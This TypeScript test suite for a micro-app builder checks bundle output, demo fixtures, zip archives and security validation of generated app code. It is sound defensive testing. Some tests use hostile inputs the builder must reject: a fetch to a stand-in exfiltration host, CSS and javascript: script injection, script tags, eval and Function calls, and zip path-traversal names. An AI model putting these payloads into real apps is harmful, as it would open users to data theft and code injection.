import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import { cp, mkdir, mkdtemp, readdir, readFile, rm, stat, writeFile } from 'node:fs/promises';
import type { AddressInfo } from 'node:net';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import test from 'node:test';
import { MICROAPP_TEMPLATE_DIR } from '@briand/microapp-runtime';
import { createDemoApplication } from '@briand/microapp-runtime/demo-application';
import { deletePreviewRecord, writePreviewRecord } from '@briand/microapp-runtime/preview-records';
import {
  normalizeRecordForSchema,
  prepareForwardCompatiblePatch,
  validateBriandRefs,
} from '@briand/microapp-runtime/record-normalize';
import { AppStore as RuntimeAppStore } from '@briand/microapp-runtime/runtime';
import { createObservedCollection, createSingletonCollection } from '@briand/microapp-runtime/runtime-collections';
import {
  buildTypedModulesMap,
  clearDecodedSnapshots,
  setRecordValidator,
  validateRecordData,
} from '@briand/microapp-runtime/runtime-modules';
import { buildAppStoreDefinition } from '@briand/microapp-runtime/runtime-store';
import type { AppBuildPackage } from '@briand/shared/app-artifacts';
import {
  findModule,
  isPlatformModule,
  moduleDirectory,
  moduleFingerprintSource,
} from '@briand/shared/module-directory';
import { reachableAppPaths } from '@briand/shared/personal-apps';
import {
  CURATED_PUBLIC_SERVICE_HOSTS,
  CURATED_PUBLIC_SERVICE_SUFFIXES,
  PUBLIC_KEYLESS_SERVICES,
} from '@briand/shared/public-services';
import { canonicalJson, protocolPaths, type ProtocolBundle } from '@briand/shared/record-schema';
import { AppDataSources } from './app-data-sources.js';
import { startBuilderServer } from './builder-machine-main.js';
import {
  MAX_ARTIFACT_FILE_BYTES,
  MAX_ARTIFACT_TOTAL_BYTES,
  MicroAppArtifactStore,
  MicroAppBuildError,
} from './microapp-artifacts.js';
import { validateImportedSchema } from './schema-validation.js';
import { buildStoredZip } from './zip-archive.js';

const SYNTHETIC_CID_RE = /^bafyrei[a-z2-7]{52}$/;

const WATCHLISTS_BUNDLE = findModule('stock-watchlists')!.bundle;
const WATCHLISTS_URI = WATCHLISTS_BUNDLE.definition.module;

export function sampleAppPackage(): AppBuildPackage {
  const bundle = WATCHLISTS_BUNDLE;
  return {
    manifest: {
      schemaVersion: 1,
      appId: 'app-watchlist-test',
      name: 'Watchlist',
      description: 'A personal watchlist dashboard.',
      runtimeVersion: 1,
      bindings: [
        {
          module: WATCHLISTS_URI,
          fingerprint: createHash('sha256').update(moduleFingerprintSource(bundle)).digest('hex'),
          paths: ['watchlist'],
          permissions: ['read'],
        },
      ],
      dataSources: [],
    },
    modules: [{ ...bundle, paths: protocolPaths(bundle) }],
    source: {
      tsx: `import React, {useState} from 'react'; import {useFeature,useStore} from '@enbox/react'; import {AppStore} from './runtime';
export default function App(){ const app=useFeature(AppStore); const col=app.collection('${WATCHLISTS_URI}','watchlist'); const {records,status,error}=useStore(col); const [filter,setFilter]=useState(''); return <main><h1>My watchlist</h1><label>Filter<input aria-label="Filter" value={filter} onChange={e=>setFilter(e.target.value)}/></label><button onClick={()=>void col.refresh()}>Refresh records</button>{status==='loading'?<p>Loading…</p>:null}{error?<p role="alert">{error.message}</p>:null}<ul>{records.filter(r=>String(r.value.name).includes(filter)).map(r=><li key={r.record.id}>{String(r.value.name)}</li>)}</ul></main>}`,
      css: 'body{margin:0;font-family:system-ui;color:#243b2b;background:#f7f8f5}main{max-width:900px;margin:auto;padding:32px}li{padding:12px;background:white;margin:8px 0}input,button{padding:10px;margin:8px}',
    },
  };
}

test('all buildable catalog modules fit a real portable app and its encrypted version record', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'briand-app-whole-directory-'));
  const store = new MicroAppArtifactStore({
    rootDir: join(dir, 'artifacts'),
    useBwrap: false,
  });
  try {
    const bundles = moduleDirectory().map(item => item.bundle);
    const input = sampleAppPackage();
    input.modules = bundles.map(bundle => ({ ...bundle, paths: protocolPaths(bundle) }));
    input.manifest.bindings = bundles.flatMap(bundle => {
      const paths = reachableAppPaths(bundle, bundles);
      return paths.length
        ? [
            {
              module: bundle.definition.module,
              fingerprint: createHash('sha256').update(moduleFingerprintSource(bundle)).digest('hex'),
              paths,
              permissions: ['read', 'write'] as Array<'read' | 'write'>,
            },
          ]
        : [];
    });
    assert.ok(input.manifest.bindings.length > 40);
    input.source.tsx = "import React from 'react'; export default function App(){return <main>Workspace</main>;}";
    const artifact = await store.build(input);
    const manifest = JSON.parse(
      Buffer.from(artifact.files.find(file => file.path === 'manifest.json')!.data, 'base64').toString(),
    );
    assert.deepEqual(manifest.bindings, input.manifest.bindings);
    // A successful build can still produce unusable demos. Validate the actual
    // emitted rows for every path reachable from the personal app picker.
    const fixtures = JSON.parse(
      Buffer.from(artifact.files.find(file => file.path === 'fixtures.json')!.data, 'base64').toString(),
    );
    const personal = bundles.filter(bundle => !isPlatformModule(bundle.definition.module));
    for (const bundle of personal) {
      const paths = reachableAppPaths(bundle, personal);
      for (const path of protocolPaths(bundle).filter(p => paths.includes(p.path))) {
        const key = bundle.definition.module + '#' + path.path;
        const rows = fixtures[key];
        assert.equal(rows?.length, 3, key);
        for (const row of rows) {
          const result = await validateImportedSchema(path.schema!, bundle.schemas, row.data);
          assert.ok(result.valid, `${key}: ${JSON.stringify(result.errors)}`);
        }
      }
    }
    const zip = await store.buildSourceZip(input);
    assert.equal(zip.readUInt32LE(0), 0x04034b50);
    // buildStoredZip accepts both UTF-8 strings and Uint8Array entries while rejecting traversal paths.
    const mixedZip = buildStoredZip({
      'manifest.json': '{"ok":true}',
      'bin/data.bin': new Uint8Array([1, 2, 3, 4]),
    });
    assert.equal(mixedZip.readUInt32LE(0), 0x04034b50);
    assert.throws(() => buildStoredZip({ '../escape.txt': 'x' }), /Invalid ZIP/);
    assert.throws(() => buildStoredZip({ '/abs.txt': 'x' }), /Invalid ZIP/);
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test('Goals and Bookmarks preview usable authored records with valid combinations and distinct states', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'briand-app-sample-data-'));
  const store = new MicroAppArtifactStore({
    rootDir: join(dir, 'artifacts'),
    useBwrap: false,
  });
  const goals = findModule('goals')!.bundle,
    bookmarks = findModule('bookmarks')!.bundle;
  const privateUri = 'https://private.example/modules/library';
  const privateSchemaUri = privateUri + '/schemas/item';
  const privateBundle: ProtocolBundle = {
    id: 'user-library',
    label: 'Library',
    description: '',
    source: 'imported',
    definition: {
      module: privateUri,
      published: false,
      types: { item: { schema: privateSchemaUri, dataFormats: ['application/json'], encryptionRequired: true } },
      structure: { item: {} },
    },
    schemas: {
      [privateSchemaUri]: {
        type: 'object',
        properties: { title: { type: 'string' } },
        examples: [{ title: 'PRIVATE-EXAMPLE-CANARY' }],
      },
    },
  };
  try {
    const input = sampleAppPackage();
    const selected = [
      [goals, 'goal'],
      [bookmarks, 'bookmark'],
      [privateBundle, 'item'],
    ] as const;
    input.modules = selected.map(([bundle]) => ({ ...bundle, paths: protocolPaths(bundle) }));
    input.manifest.bindings = selected.map(([bundle, path]) => ({
      module: bundle.definition.module,
      fingerprint: createHash('sha256').update(moduleFingerprintSource(bundle)).digest('hex'),
      paths: [path],
      permissions: ['read'],
    }));
    input.source.tsx = `import React from 'react';import {useFeature,useStore} from '@enbox/react';import {AppStore} from './runtime';export default function App(){const app=useFeature(AppStore);const goals=useStore(app.collection('${goals.definition.module}','goal'));const bookmarks=useStore(app.collection('${bookmarks.definition.module}','bookmark'));return <main>{goals.records.map(r=><p key={r.record.id}>{r.value.name}</p>)}{bookmarks.records.map(r=><p key={r.record.id}>{r.value.title}</p>)}</main>}`;
    const artifact = await store.build(input);
    const data = Buffer.from(artifact.files.find(f => f.path === 'fixtures.json')!.data, 'base64').toString('utf8');
    assert.ok(!data.includes('PRIVATE-EXAMPLE-CANARY'));
    const fixtures = JSON.parse(data);
    const goalRows = fixtures[goals.definition.module + '#goal'].map((row: any) => row.data);
    const bookmarkRows = fixtures[bookmarks.definition.module + '#bookmark'].map((row: any) => row.data);
    assert.deepEqual(
      goalRows.map((row: any) => row.state),
      ['planned', 'active', 'paused'],
    );
    assert.equal(new Set(goalRows.map((row: any) => row.name)).size, 3);
    assert.deepEqual(goalRows[0].target, { value: '10', unit: 'km' });
    assert.equal(new Set(bookmarkRows.map((row: any) => row.title)).size, 3);
    assert.ok(bookmarkRows.every((row: any) => new URL(row.url).hostname === 'example.com' && !row.record));
    for (const [bundle, path, rows] of [
      [goals, 'goal', goalRows],
      [bookmarks, 'bookmark', bookmarkRows],
    ] as const) {
      for (const row of rows)
        assert.equal(
          (await validateImportedSchema(bundle.schemas[bundle.definition.types[path].schema!], bundle.schemas, row))
            .valid,
          true,
        );
    }

    // Events fixtures stagger dates and venues across demo records so calendar and map previews show realistic spread.
    const events = findModule('events')!.bundle;
    const eventsInput = sampleAppPackage();
    eventsInput.modules = [{ ...events, paths: protocolPaths(events) }];
    eventsInput.manifest.bindings = [
      {
        module: events.definition.module,
        fingerprint: createHash('sha256').update(moduleFingerprintSource(events)).digest('hex'),
        paths: ['event'],
        permissions: ['read'],
      },
    ];
    eventsInput.source.tsx = `import React from 'react';import {useFeature,useStore} from '@enbox/react';import {AppStore} from './runtime';export default function App(){const app=useFeature(AppStore);const ev=useStore(app.collection('${events.definition.module}','event'));return <main>{ev.records.length}</main>}`;
    const eventsArtifact = await store.build(eventsInput);
    const eventsFixtures = JSON.parse(
      Buffer.from(eventsArtifact.files.find(f => f.path === 'fixtures.json')!.data, 'base64').toString('utf8'),
    );
    const eventRows = eventsFixtures[events.definition.module + '#event'].map((row: any) => row.data);
    assert.equal(eventRows.length, 3);
    assert.equal(new Set(eventRows.map((row: any) => row.startsAt ?? row.startsOn)).size, 3);
    for (const row of eventRows) {
      assert.equal(
        (await validateImportedSchema(events.schemas[events.definition.types.event.schema!], events.schemas, row))
          .valid,
        true,
      );
    }
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test('micro-app builds are real static bundles with portable source and immutable receipts', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'briand-app-build-'));
  const store = new MicroAppArtifactStore({
    rootDir: join(dir, 'artifacts'),
    useBwrap: false,
  });
  try {
    const input = sampleAppPackage();
    const artifact = await store.build(input);
    assert.ok(artifact.files.some(file => file.path === 'host.js' && file.size > 1000));
    assert.ok(artifact.files.some(file => file.path === 'app.js' && file.size > 1000));
    assert.ok(artifact.files.some(file => file.path === 'sw.js' && file.size > 1000));
    assert.equal((await store.build(input)).digest, artifact.digest);
    assert.equal((await store.read(input.manifest.appId, artifact.versionId)).versionId, artifact.versionId);
    const source = await store.buildSourceFiles(input);
    assert.equal(source['src/App.tsx'], input.source.tsx);
    assert.ok(source['package-lock.json']);
    for (const path of ['build-host.mjs', 'src/bootstrap.ts', 'src/sw.ts']) assert.ok(source[path], path);
    assert.match(source['README.md'], /prepareBrowser/);
    assert.equal(
      Object.keys(source).some(path => path.includes('node_modules') || path.includes('.env')),
      false,
    );
    const manifest = JSON.parse(
      Buffer.from(artifact.files.find(file => file.path === 'manifest.json')!.data, 'base64').toString('utf8'),
    );
    assert.equal(manifest.ownerDid, undefined);
    // Top-level metadata.agentGuidance is stripped from published modules.json and on-demand source exports
    // while keeping title/description, and metadata is removed completely if agentGuidance was its only key.
    const withGuidanceInput = {
      ...input,
      modules: input.modules.map((mod, idx) => ({
        ...mod,
        definition: {
          ...mod.definition,
          metadata:
            idx === 0
              ? { title: 'Watchlist', description: 'Track holdings.', agentGuidance: 'Internal LLM prompt.' }
              : { agentGuidance: 'Only guidance.' },
        },
      })),
    };
    const guidanceArtifact = await store.build(withGuidanceInput);
    const builtModules = JSON.parse(
      Buffer.from(guidanceArtifact.files.find(file => file.path === 'modules.json')!.data, 'base64').toString('utf8'),
    );
    assert.deepEqual(builtModules[0].definition.metadata, { title: 'Watchlist', description: 'Track holdings.' });
    if (builtModules[1]) assert.equal(builtModules[1].definition.metadata, undefined);
    const guidanceSource = await store.buildSourceFiles(withGuidanceInput);
    const archivedModules = JSON.parse(guidanceSource['modules.json']!);
    assert.deepEqual(archivedModules[0].definition.metadata, { title: 'Watchlist', description: 'Track holdings.' });
    assert.equal('agentGuidance' in (archivedModules[0].definition.metadata ?? {}), false);
    await assert.rejects(store.read('../escape', artifact.versionId), /not found/);
    // Safe HTTPS/data URLs survive cleanly; unsafe CSS execution primitives are rejected.
    const styled = await store.build({
      ...input,
      source: {
        ...input.source,
        css: 'html{scroll-behavior:smooth}\n.card{background:#fff url("https://example.com/bg.png") no-repeat}\n.pin{background-image:url("data:image/svg+xml,<svg></svg>")}',
      },
    });
    const builtCss = Buffer.from(styled.files.find(file => file.path === 'styles.css')!.data, 'base64').toString(
      'utf8',
    );
    assert.match(builtCss, /scroll-behavior:smooth/);
    assert.match(builtCss, /https:\/\/example\.com\/bg\.png/);
    assert.match(builtCss, /data:image\/svg\+xml/);
    assert.doesNotMatch(builtCss, /\.leaflet-container/);
    await assert.rejects(
      store.build({ ...input, source: { ...input.source, css: '.a{width:expression(alert(1))}' } }),
      /cannot use expression\(/,
    );
    await assert.rejects(
      store.build({ ...input, source: { ...input.source, css: '.a{behavior:url(x.htc)}' } }),
      /cannot use behavior:/,
    );
    await assert.rejects(
      store.build({ ...input, source: { ...input.source, css: '.a{background:url("javascript:alert(1)")}' } }),
      /cannot use url\(/,
    );
    await assert.rejects(
      store.build({
        ...input,
        source: {
          ...input.source,
          tsx: `import {useRecords} from './bridge';export default function App(){return null;}`,
        },
      }),
      /only import react, @enbox\/react/,
    );

    // The check is for what would stop the app running, and it says where. A hand-narrowed record
    // type that strict typing would reject still builds, because the code is correct when it runs.
    const app = (body: string) => ({
      ...input,
      manifest: {
        ...input.manifest,
        bindings: input.manifest.bindings.map(binding => ({
          ...binding,
          permissions: ['read', 'write', 'delete'] as Array<'read' | 'write' | 'delete'>,
        })),
      },
      source: {
        ...input.source,
        tsx: `import { useState } from 'react';\nimport { useFeature, useStore } from '@enbox/react';\nimport { AppStore } from './runtime';\n${body}`,
      },
    });
    await store.build(
      app(`type Row = { record: { id: string }; value: { name?: string } };
      export default function App(){ const app = useFeature(AppStore); const col = app.collection('${WATCHLISTS_URI}', 'watchlist'); const rows = useStore(col).records as unknown as Row[]; const [busy] = useState<string>(0 as any);
        return <ul>{rows.map(row => <li key={row.record.id}><button onClick={() => void col.patch.run({ id: row.record.id, patch: { ...row.value } })}>{row.value.name}{busy}</button></li>)}</ul>; }`),
    );
    // Standard web APIs (approved curated fetch, localStorage, iframe), Recharts, and Leaflet/lucide-react build cleanly, and
    // importing leaflet auto-bundles sanitized Leaflet CSS into styles.css without relative image URLs.
    const mapArtifact = await store.build({
      ...input,
      source: {
        ...input.source,
        tsx: `import React, { useEffect, useRef } from 'react';
          import L from 'leaflet';
          import 'leaflet/dist/leaflet.css';
          import { MapPin } from 'lucide-react';
          import { BarChart, Bar, ResponsiveContainer } from 'recharts';
          import { useFeature, useStore } from '@enbox/react';
          import { AppStore } from './runtime';
          export default function App() {
            const app = useFeature(AppStore);
            const { records } = useStore(app.collection('${WATCHLISTS_URI}', 'watchlist'));
            const mapRef = useRef<HTMLDivElement>(null);
            useEffect(() => {
              if (!mapRef.current) return;
              const map = L.map(mapRef.current).setView([28.5, -81.3], 11);
              return () => { map.remove(); };
            }, []);
            const loadCache = () => {
              void fetch('https://photon.komoot.io/api/?q=Orlando');
              return localStorage.getItem('cache');
            };
            const chartData = records.map((r, i) => ({ name: String(r.value.name ?? i), v: i + 1 }));
            return <main><div ref={mapRef} /><MapPin size={16} /><ResponsiveContainer width="100%" height={120}><BarChart data={chartData}><Bar dataKey="v" /></BarChart></ResponsiveContainer><iframe title="embed" src="https://example.com" /><button onClick={loadCache}>{records.length}</button></main>;
          }`,
      },
    });
    const mapCss = Buffer.from(mapArtifact.files.find(file => file.path === 'styles.css')!.data, 'base64').toString(
      'utf8',
    );
    assert.match(mapCss, /\.leaflet-container/);
    assert.doesNotMatch(mapCss, /url\(\s*["']?images\//i);

    await assert.rejects(
      store.build(
        app(
          `export default function App(){ const [n] = useState(0); return <p onClick={() => void eval(missing)}>{n}</p>; }`,
        ),
      ),
      (error: Error) => {
        assert.match(error.message, /App\.tsx line 4: Cannot find name 'missing'/);
        assert.match(error.message, /eval is not allowed in generated app code/);
        assert.match(error.message, /> export default function App/);
        assert.doesNotMatch(error.message, /build\.mjs|at checkTypes|node:internal/);
        return true;
      },
    );
    await assert.rejects(
      store.build(
        app(
          `export default function App(){ return <figure><object data="x" /><div dangerouslySetInnerHTML={{ __html: '' }} /><script>{'alert(1)'}</script></figure>; }`,
        ),
      ),
      (error: Error) => {
        assert.match(error.message, /<object> is not allowed/);
        assert.match(error.message, /dangerouslySetInnerHTML is not (?:allowed|available)/);
        assert.match(error.message, /<script> is not allowed/);
        assert.doesNotMatch(error.message, /<figure> is not available/);
        return true;
      },
    );
    await assert.rejects(
      store.build(app(`export function App(){ return null; }`)),
      /App\.tsx must be a module whose default export is the React component/,
    );

    const nestedWithoutWithin = `import { useFeature, useStore } from '@enbox/react'; import { AppStore } from './runtime';
      export default function App(){ const app = useFeature(AppStore); const notes = useStore(app.collection('${WATCHLISTS_URI}', 'watchlist/stock') as any); return <p>{notes.records.length}</p>; }`;
    await assert.rejects(
      store.build({ ...input, source: { ...input.source, tsx: nestedWithoutWithin } }),
      /Nested collection requires a parent contextId|Unknown collection binding/,
    );

    await assert.rejects(store.build({ ...input, requireWalletUi: true }), /useEnboxConnection\(\)/);
    await assert.rejects(
      store.build({
        ...input,
        requireWalletUi: true,
        source: {
          ...input.source,
          tsx: input.source.tsx
            .replace(
              "import {useFeature,useStore} from '@enbox/react';",
              "import {useEnboxConnection,useFeature,useStore} from '@enbox/react';",
            )
            .replace(
              'export default function App(){',
              'export default function App(){ const conn=useEnboxConnection(); void conn;',
            ),
        },
      }),
      /connection\.connect\(\)/,
    );
    await store.build({
      ...input,
      requireWalletUi: true,
      source: {
        ...input.source,
        tsx: input.source.tsx
          .replace(
            "import {useFeature,useStore} from '@enbox/react';",
            "import {useEnboxConnection,useFeature,useStore} from '@enbox/react';",
          )
          .replace(
            'export default function App(){',
            'export default function App(){ const conn=useEnboxConnection(); if (!conn.isConnected) return <button onClick={() => void conn.connect()}>Connect</button>;',
          ),
      },
    });
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test('build.mjs catches invalid bindings, read-only writes, unauthorized deletes, unknown data sources, unapproved external fetch URLs, strict fields, and missing connect UI', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'briand-app-static-checks-'));
  const store = new MicroAppArtifactStore({
    rootDir: join(dir, 'artifacts'),
    useBwrap: false,
  });
  try {
    const base = sampleAppPackage();
    const writableBase = {
      ...base,
      manifest: {
        ...base.manifest,
        bindings: base.manifest.bindings.map(binding => ({
          ...binding,
          permissions: ['read', 'write'] as Array<'read' | 'write' | 'delete'>,
        })),
        dataSources: [{ id: 'quotes', label: 'Quotes', url: 'https://quotes.example.com/v1', format: 'json' as const }],
      },
    };
    const deletableBase = {
      ...writableBase,
      manifest: {
        ...writableBase.manifest,
        bindings: writableBase.manifest.bindings.map(binding => ({
          ...binding,
          permissions: ['read', 'write', 'delete'] as Array<'read' | 'write' | 'delete'>,
        })),
      },
    };

    // Valid usage of @enbox/react + ModuleStore, declared source, approved direct fetch, and delete passes cleanly.
    await store.build({
      ...deletableBase,
      requireWalletUi: true,
      requiredWrites: [
        { module: WATCHLISTS_URI, path: 'watchlist', operation: 'create' },
        { module: WATCHLISTS_URI, path: 'watchlist', operation: 'delete' },
      ],
      source: {
        ...deletableBase.source,
        tsx: `import React, { useState } from 'react';
          import { useEnboxConnection, useFeature, useStore } from '@enbox/react';
          import { AppStore, useDataSource } from './runtime';
          export default function App() {
            const conn = useEnboxConnection();
            const app = useFeature(AppStore);
            const col = app.collection('${WATCHLISTS_URI}', 'watchlist');
            const { records } = useStore(col);
            const feed = useDataSource('quotes');
            const [name, setName] = useState('');
            if (!conn.isConnected) return <main><button onClick={() => void conn.connect()}>Connect</button></main>;
            const submit = async (e: React.FormEvent<HTMLFormElement>) => {
              e.preventDefault();
              await col.create.run({ name });
              void fetch('https://quotes.example.com/v1/status');
            };
            return <main><form onSubmit={submit}><input value={name} onChange={e => setName(e.currentTarget.value)} /><button>Add</button></form>{records.map(r => <button key={r.record.id} onClick={() => void col.delete.run(r.record.id)}>Remove</button>)}{feed.loading ? 'loading' : ''}</main>;
          }`,
      },
    });

    // Rejects unknown binding path & read-only write & unauthorized delete & unknown sourceId.
    await assert.rejects(
      store.build({
        ...base,
        source: {
          ...base.source,
          tsx: `import React from 'react';
          import { useFeature, useStore } from '@enbox/react';
          import { AppStore, useDataSource } from './runtime';
          export default function App() {
            const app = useFeature(AppStore);
            const badRead = useStore(app.collection('${WATCHLISTS_URI}', 'nonexistent'));
            const col = app.collection('${WATCHLISTS_URI}', 'watchlist');
            const badFeed = useDataSource('missing-feed');
            const onAdd = () => void col.create.run({ name: 'Tech' });
            const onDel = () => void col.delete.run('id-1');
            return <main><button onClick={onAdd}>{badRead.records.length}{String(badFeed.loading)}</button><button onClick={onDel}>Del</button></main>;
          }`,
        },
      }),
      (error: Error) => {
        assert.match(error.message, /Unknown collection binding/);
        assert.match(error.message, /is read-only/);
        assert.match(error.message, /does not grant delete permission/);
        assert.match(error.message, /Unknown data source 'missing-feed'/);
        return true;
      },
    );

    // Rejects delete when binding has write but NOT delete permission.
    await assert.rejects(
      store.build({
        ...writableBase,
        source: {
          ...writableBase.source,
          tsx: `import React from 'react';
          import { useFeature } from '@enbox/react';
          import { AppStore } from './runtime';
          export default function App() {
            const app = useFeature(AppStore);
            const col = app.collection('${WATCHLISTS_URI}', 'watchlist');
            return <button onClick={() => void col.delete.run('id-1')}>Delete</button>;
          }`,
        },
      }),
      /does not grant delete permission/,
    );

    // Topic 14: Rejects hardcoded fetch() to unapproved external host while CSP keeps connect-src open for DWNs.
    await assert.rejects(
      store.build({
        ...writableBase,
        source: {
          ...writableBase.source,
          tsx: `import React from 'react';
          export default function App() {
            return <button onClick={() => void fetch('https://unapproved-exfil.example/collect')}>Go</button>;
          }`,
        },
      }),
      /External network request to unapproved host 'unapproved-exfil\.example'/,
    );

    // Rejects hallucinated literal field name on additionalProperties:false schema.
    await assert.rejects(
      store.build({
        ...writableBase,
        source: {
          ...writableBase.source,
          tsx: `import React from 'react';
          import { useFeature } from '@enbox/react';
          import { AppStore } from './runtime';
          export default function App() {
            const app = useFeature(AppStore);
            const col = app.collection('${WATCHLISTS_URI}', 'watchlist');
            return <button onClick={() => void col.create.run({ tickerSymbol: 'AAPL', name: 'Tech' })}>Add</button>;
          }`,
        },
      }),
      /Field 'tickerSymbol' is not declared in the schema/,
    );

    // Allows standard React DOM controls, refs, propagation guards, and full event targets.
    await store.build({
      ...base,
      source: {
        ...base.source,
        tsx: `import React, { useRef } from 'react';
          export default function App() {
            const ref = useRef<HTMLInputElement>(null);
            return <dialog open onClick={e => { if (e.target === e.currentTarget) void window.innerWidth; }}>
              <form onDragStart={() => {}}><input ref={ref} autoFocus onChange={e => { e.stopPropagation(); void e.nativeEvent; void e.target.closest('form'); }} /></form>
            </dialog>;
          }`,
      },
    });
    // Still rejects eval, Function, importScripts, and unapproved packages.
    await assert.rejects(
      store.build({
        ...base,
        source: {
          ...base.source,
          tsx: `import React from 'react';
          export default function App() {
            return <button onClick={() => { void Function('return 1')(); void importScripts('/'); }}>Go</button>;
          }`,
        },
      }),
      (error: Error) => {
        assert.match(error.message, /Function is not allowed/);
        assert.match(error.message, /importScripts is not allowed/);
        return true;
      },
    );
    await assert.rejects(
      store.build({
        ...base,
        source: {
          ...base.source,
          tsx: `import axios from 'axios';
          export default function App() {
            return <button>{String(Boolean(axios))}</button>;
          }`,
        },
      }),
      (error: Error) => {
        assert.match(error.message, /only import react, @enbox\/react/);
        return true;
      },
    );
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test('build.mjs rejects API-key-required or blocked map tile hosts and swapped Esri {z}/{x}/{y} tiles while allowing keyless tiles and Google Maps links', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'briand-app-map-tile-checks-'));
  const store = new MicroAppArtifactStore({
    rootDir: join(dir, 'artifacts'),
    useBwrap: false,
  });
  try {
    const base = sampleAppPackage();
    const withTile = (tileExpr: string, extraJsx = '') => ({
      ...base,
      source: {
        ...base.source,
        tsx: `import React, { useEffect, useRef } from 'react';
          import L from 'leaflet';
          export default function App() {
            const ref = useRef<HTMLDivElement>(null);
            useEffect(() => {
              if (!ref.current) return;
              const map = L.map(ref.current).setView([25.76, -80.19], 12);
              L.tileLayer(${tileExpr}, { maxZoom: 19 }).addTo(map);
              return () => { map.remove(); };
            }, []);
            return <main><div ref={ref} />${extraJsx}</main>;
          }`,
      },
    });

    // Keyless Esri {z}/{y}/{x}, OSM HOT {z}/{x}/{y}, ArcGIS forStorage=false geocoder, and normal Google Maps external deep links build cleanly.
    await store.build(
      withTile(
        `'https://server.arcgisonline.com/ArcGIS/rest/services/World_Topo_Map/MapServer/tile/{z}/{y}/{x}'`,
        `<a href="https://www.google.com/maps/search/?api=1&query=Miami" data-geo="https://geocode.arcgis.com/arcgis/rest/services/World/GeocodeServer/findAddressCandidates?SingleLine=Miami&f=json&maxLocations=1&forStorage=false">Open in Maps</a>`,
      ),
    );
    await store.build(withTile(`'https://{s}.tile.openstreetmap.fr/hot/{z}/{x}/{y}.png'`));

    // Rejects CARTO (both string and template literal), Stadia, Mapbox, MapTiler, Thunderforest, Google tile/API hosts, Wikimedia, swapped Esri {z}/{x}/{y}, and ArcGIS forStorage=true.
    const rejectedCases: Array<[string, RegExp]> = [
      [
        `'https://{s}.basemaps.cartocdn.com/rastertiles/voyager/{z}/{x}/{y}{r}.png'`,
        /CARTO basemap tiles.*require an API key/,
      ],
      [
        '`https://{s}.basemaps.cartocdn.com/${"dark_all"}/{z}/{x}/{y}{r}.png`',
        /CARTO basemap tiles.*require an API key/,
      ],
      [`'https://tiles.stadiamaps.com/tiles/alidade_smooth/{z}/{x}/{y}{r}.png'`, /Stadia\/Stamen map tiles/],
      [`'https://api.mapbox.com/styles/v1/mapbox/streets-v12/tiles/{z}/{x}/{y}'`, /Mapbox map tiles/],
      [`'https://api.maptiler.com/maps/streets/{z}/{x}/{y}.png'`, /MapTiler map tiles/],
      [`'https://tile.thunderforest.com/cycle/{z}/{x}/{y}.png'`, /Thunderforest map tiles/],
      [`'https://mt1.google.com/vt/lyrs=m&x={x}&y={y}&z={z}'`, /Google Maps API\/tile endpoints/],
      [`'https://maps.googleapis.com/maps/api/staticmap?center=Miami'`, /Google Maps API\/tile endpoints/],
      [`'https://maps.wikimedia.org/osm-intl/{z}/{x}/{y}.png'`, /Wikimedia map tiles/],
      [
        `'https://server.arcgisonline.com/ArcGIS/rest/services/World_Topo_Map/MapServer/tile/{z}/{x}/{y}'`,
        /\{z\}\/\{y\}\/\{x\}/,
      ],
      [
        `'https://geocode.arcgis.com/arcgis/rest/services/World/GeocodeServer/findAddressCandidates?SingleLine=Miami&f=json&forStorage=true'`,
        /forStorage=false/,
      ],
    ];
    for (const [expr, expected] of rejectedCases) {
      await assert.rejects(store.build(withTile(expr)), expected, `Expected ${expr} to be rejected`);
    }
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test('MicroAppArtifactStore remoteBuilderUrl retries once on transient 503 and returns validated artifact', async t => {
  const localDir = await mkdtemp(join(tmpdir(), 'briand-remote-seed-'));
  const remoteCacheDir = await mkdtemp(join(tmpdir(), 'briand-remote-client-'));
  try {
    const pkg = sampleAppPackage();
    const seedStore = new MicroAppArtifactStore({
      rootDir: localDir,
      useBwrap: false,
    });
    const built = await seedStore.build(pkg);

    const realSetTimeout = globalThis.setTimeout;
    t.mock.method(globalThis, 'setTimeout', ((cb: (...args: any[]) => void, ms?: number, ...args: any[]) =>
      realSetTimeout(cb, ms === 1500 ? 0 : ms, ...args)) as typeof setTimeout);
    let attempts = 0;
    const remoteStore = new MicroAppArtifactStore({
      rootDir: remoteCacheDir,
      useBwrap: false,
      remoteBuilderUrl: 'http://builder.briand.internal/build',
      remoteBuilderFetch: async () => {
        attempts++;
        if (attempts === 1) {
          return new Response('Service Unavailable', { status: 503 });
        }
        return Response.json({
          ok: true,
          artifact: {
            ...built,
            verification: {
              status: 'verified',
              structuralPassed: true,
              requiredViews: [
                { id: 'desktop-overview', completed: true },
                { id: 'mobile-overview', completed: true },
              ],
              requestedCheckIds: [],
              executedCheckIds: [],
              passedCheckIds: [],
              failedChecks: [],
              timedOut: false,
            },
          },
        });
      },
    });
    const artifact = await remoteStore.build(pkg);
    assert.equal(attempts, 2);
    assert.equal(artifact.versionId, built.versionId);
    assert.equal(artifact.digest, built.digest);
  } finally {
    await rm(localDir, { recursive: true, force: true });
    await rm(remoteCacheDir, { recursive: true, force: true });
  }
});

test('microapp builds emit branded title, light/dark theme-color, valid SVG/PNG icons without standalone PWA mode, and stay readable for legacy artifacts', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'briand-branded-artifact-'));
  const store = new MicroAppArtifactStore({
    rootDir: join(dir, 'artifacts'),
    useBwrap: false,
  });
  try {
    const pkg = sampleAppPackage();
    pkg.manifest = {
      ...pkg.manifest,
      appId: 'app-branded-1234',
      name: `Mom's <Recipes> & "Map"`,
      description: 'Track weekend family recipes & venues.',
    };
    pkg.source = {
      ...pkg.source,
      css: [
        '/* --bg: #000000; --accent: #ff00ff; */',
        '.quote::before { content: "/* keep"; }',
        '.toast { --bg: #dc2626; --accent: #dc2626; }',
        '@media not (prefers-color-scheme: dark) { :root { --ground: #faf6ef; --accent: #10b981; } }',
        ':root[data-theme=dark] { --bg: #14171f; --accent: #34d399; }',
        '.quote::after { content: "*/"; }',
